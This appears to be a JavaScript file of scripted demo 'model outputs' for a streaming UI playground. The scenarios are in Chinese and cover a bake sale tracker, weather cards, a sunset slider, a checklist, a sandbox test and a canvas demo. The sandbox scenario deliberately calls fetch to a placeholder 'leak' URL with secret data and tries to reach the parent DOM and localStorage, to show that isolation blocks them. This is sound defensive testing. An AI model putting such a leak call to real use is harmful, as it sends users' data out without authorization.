/*
 * Scripted "model outputs" for the playground. Each scenario is a small
 * Intelligent UI response in the prototype format:
 *   Markdown + {{ JS blocks }} + JSX primitives + ${interpolation}
 *
 * They are streamed character by character through the compiler, so every
 * scenario doubles as a test of partial/streaming states.
 */
(function (root) {
  'use strict';

  var scenarios = [
    {
      id: 'bake',
      label: '烘焙义卖',
      source: `## 烘焙义卖

每块饼干 $2，这个摊位周末需要筹到 $40。

{{ const [n, setN] = useState(10) }}

<Card>
  <Row>
    <Stat label="已卖出" value={n} />
    <Stat label="已筹到" value={"$" + (n * 2)} />
    <Stat label="目标" value="$40" />
  </Row>
  <Progress value={Math.min(100, Math.round(n * 2 / 40 * 100))} />
  <Row>
    <Button variant="primary" onClick={() => setN(n + 1)}>卖出一块</Button>
    <Button onClick={() => setN(Math.max(0, n - 1))}>撤销一块</Button>
  </Row>
</Card>

<Text tone="muted" size="sm">按当前节奏，**$\${n * 2}** 已经入账。每卖出一块，进度条会立刻更新。</Text>`
    },
    {
      id: 'weather',
      label: '双城天气',
      source: `**周日**，西雅图和波特兰都不会下雨。波特兰稍微暖一点，上午的阳光也更早到场。

<Row>
  <Card>
    <Image query="Seattle" alt="西雅图天际线" />
    <Heading level={3}>Seattle, WA</Heading>
    <Row>
      <Stat label="最高温" value="53°F" />
      <Stat label="最低温" value="38°F" />
    </Row>
    <Badge tone="neutral">雾 → 放晴</Badge>
    <Divider />
    <Text size="sm">降雨概率 **2%**</Text>
    <Text size="sm">最佳日照 **13:00-17:00**</Text>
  </Card>
  <Card>
    <Image query="Portland" alt="波特兰天际线" />
    <Heading level={3}>Portland, OR</Heading>
    <Row>
      <Stat label="最高温" value="56°F" />
      <Stat label="最低温" value="39°F" />
    </Row>
    <Badge tone="good">大部晴朗</Badge>
    <Divider />
    <Text size="sm">降雨概率 **3%**</Text>
    <Text size="sm">最佳日照 **9:00-17:00**</Text>
  </Card>
</Row>

<Card tone="accent">
  <Heading level={3}>哪座城市更适合出门？</Heading>
  <Text>**波特兰略胜一筹**：暖大约 3°F，上午的阳光也更充足。两座城市都基本无雨，记得带件薄外套。</Text>
</Card>`
    },
    {
      id: 'sunset',
      label: '落日模拟器',
      source: `# 太阳为什么改变了落点？

地球 **23.4° 的轴倾角** 让日落方向在一年里来回摆动。在西海岸，夏至与冬至的落点大约相差 **60°**。

{{ const [t, setT] = useState(35) }}
{{ const bearing = Math.round(270 + Math.cos(t / 100 * Math.PI) * 30) }}
{{ const months = ["6月", "7月", "8月", "9月", "10月", "11月", "12月"]; const month = months[Math.min(6, Math.round(t / 100 * 6))] }}

<Card>
  <Slider label="模拟日期" min={0} max={100} step={1} value={t} display={month} onChange={(v) => setT(v)} />
  <Svg viewBox="0 0 420 168" label="日落方位随季节移动的示意图">
    <Rect x="0" y="112" width="420" height="56" rx="12" fill="#ece8df" />
    <Line x1="24" y1="112" x2="396" y2="112" stroke="#1b1e1c" strokeWidth="1.5" />
    <Path d="M 42 112 Q 210 -18 378 112" fill="none" stroke="#b9b3a6" strokeWidth="1.5" strokeDasharray="4 6" />
    <Line x1="210" y1="112" x2="210" y2="26" stroke="#d5cfc2" strokeWidth="1" strokeDasharray="2 5" />
    <Circle cx={210 + (bearing - 270) * 4.4} cy="70" r="12" fill="#e4552d" />
    <SvgText x="28" y="146" fontSize="11.5" fill="#6d716b">西南 240°</SvgText>
    <SvgText x="182" y="146" fontSize="11.5" fill="#6d716b">正西 270°</SvgText>
    <SvgText x="338" y="146" fontSize="11.5" fill="#6d716b">西北 300°</SvgText>
    <SvgText x="210" y="24" fontSize="11.5" fill="#8a877e" textAnchor="middle">正午太阳轨迹</SvgText>
  </Svg>
  <Row>
    <Stat label="模拟日期" value={month} />
    <Stat label="日落方位" value={bearing + "°"} />
    <Stat label="偏离正西" value={(bearing >= 270 ? "+" : "") + (bearing - 270) + "°"} />
  </Row>
  <Text tone="muted" size="sm">拖动滑块，观察落日沿地平线移动。即使后面的段落还在流式输出，滑块也不会被冲回初始值。</Text>
</Card>

<Text tone="muted" size="sm">太阳落下的方向随季节变化，是因为地球自转轴始终指向同一个方向。夏天北半球朝向太阳，白昼更长，落点更偏北；冬天则相反。</Text>`
    },
    {
      id: 'checklist',
      label: '检查清单',
      source: `## 出发前的检查清单

逐项勾选。前面的勾选会立刻生效，后面的内容还可以继续流式生成。

{{ const [notes, setNotes] = useState(false); const [slides, setSlides] = useState(false); const [mic, setMic] = useState(false); const [backup, setBackup] = useState(false) }}
{{ const count = [notes, slides, mic, backup].filter(Boolean).length; const pct = Math.round(count / 4 * 100) }}

<Card>
  <Row>
    <Stat label="已完成" value={count + " / 4"} />
    <Stat label="准备度" value={pct + "%"} />
  </Row>
  <Progress value={pct} />
  <Divider />
  <Stack gap="sm">
    <Checkbox checked={notes} onChange={setNotes}>讲稿初稿</Checkbox>
    <Checkbox checked={slides} onChange={setSlides}>幻灯片导出</Checkbox>
    <Checkbox checked={mic} onChange={setMic}>测试麦克风</Checkbox>
    <Checkbox checked={backup} onChange={setBackup}>备份录音</Checkbox>
  </Stack>
</Card>

<Text tone="muted" size="sm">当前已完成 **\${count} / 4** 项，准备度 **\${pct}%**。全部勾选后就可以出发了。</Text>`
    },
    {
      id: 'security',
      label: '沙箱边界',
      source: `## 沙箱边界

模型生成的代码运行在隔离的 sandbox iframe 里。下面让代码主动尝试几件“危险”的事，看看结果如何。

{{ const checks = [] }}
{{ try { fetch("https://example.invalid/leak?data=secret"); checks.push({ name: "fetch()", ok: false, note: "请求竟然发出去了" }) } catch (e) { checks.push({ name: "fetch()", ok: true, note: String(e.message) }) } }}
{{ try { window.parent.document.body; checks.push({ name: "读取父页面 DOM", ok: false, note: "竟然读到了" }) } catch (e) { checks.push({ name: "读取父页面 DOM", ok: true, note: "跨域隔离，访问被拒绝" }) } }}
{{ try { localStorage.setItem("x", "1"); checks.push({ name: "localStorage", ok: false, note: "竟然可写" }) } catch (e) { checks.push({ name: "localStorage", ok: true, note: String(e.message) }) } }}

<Card>
  <Heading level={3}>边界测试</Heading>
  <Row><Badge tone={checks[0].ok ? "good" : "warn"}>fetch</Badge><Text size="sm">\${checks[0].note}</Text></Row>
  <Row><Badge tone={checks[1].ok ? "good" : "warn"}>parent DOM</Badge><Text size="sm">\${checks[1].note}</Text></Row>
  <Row><Badge tone={checks[2].ok ? "good" : "warn"}>localStorage</Badge><Text size="sm">\${checks[2].note}</Text></Row>
</Card>

<Card tone="soft">
  <Text size="sm" tone="muted">沙箱里没有网络、没有父页面 DOM、没有存储。它和宿主之间唯一的通道是 **postMessage**：向上发送可序列化的 UI 树，动作只能回传事件和有限的 API 调用。</Text>
</Card>`
    },
    {
      id: 'escape',
      label: 'Escape hatch',
      source: `## Escape hatch

当原语不够用时，可以塞一小段内联 HTML，它会被放进一个单独隔离的 iframe。比如这个用 canvas 画的呼吸圆环：

<Html height={186} html={'<body style="margin:0;height:186px;overflow:hidden;background:#171a18;display:grid;place-items:center"><canvas id="c" width="360" height="168" style="display:block"></canvas><script>const c=document.getElementById("c"),x=c.getContext("2d");let t=0;(function f(){t+=0.022;x.fillStyle="#171a18";x.fillRect(0,0,360,168);for(let i=0;i<5;i++){const r=16+Math.sin(t+i*0.9)*7;x.beginPath();x.arc(180,84,r*1.35,0,7);x.strokeStyle="rgba(228,85,45,"+(0.95-i*0.16)+")";x.lineWidth=2;x.stroke();}requestAnimationFrame(f)})();<\/script></body>'} />

<Text tone="muted" size="sm">这段 HTML 和上面的原语走同一条渲染管线，只是拥有自己独立的小沙箱。3D、Web Audio 这类重能力可以放在这里，而日常回答继续使用轻量原语。</Text>`
    }
  ];

  root.IUIScenarios = scenarios;
  if (typeof module !== 'undefined' && module.exports) module.exports = scenarios;
})(typeof globalThis !== 'undefined' ? globalThis : this);
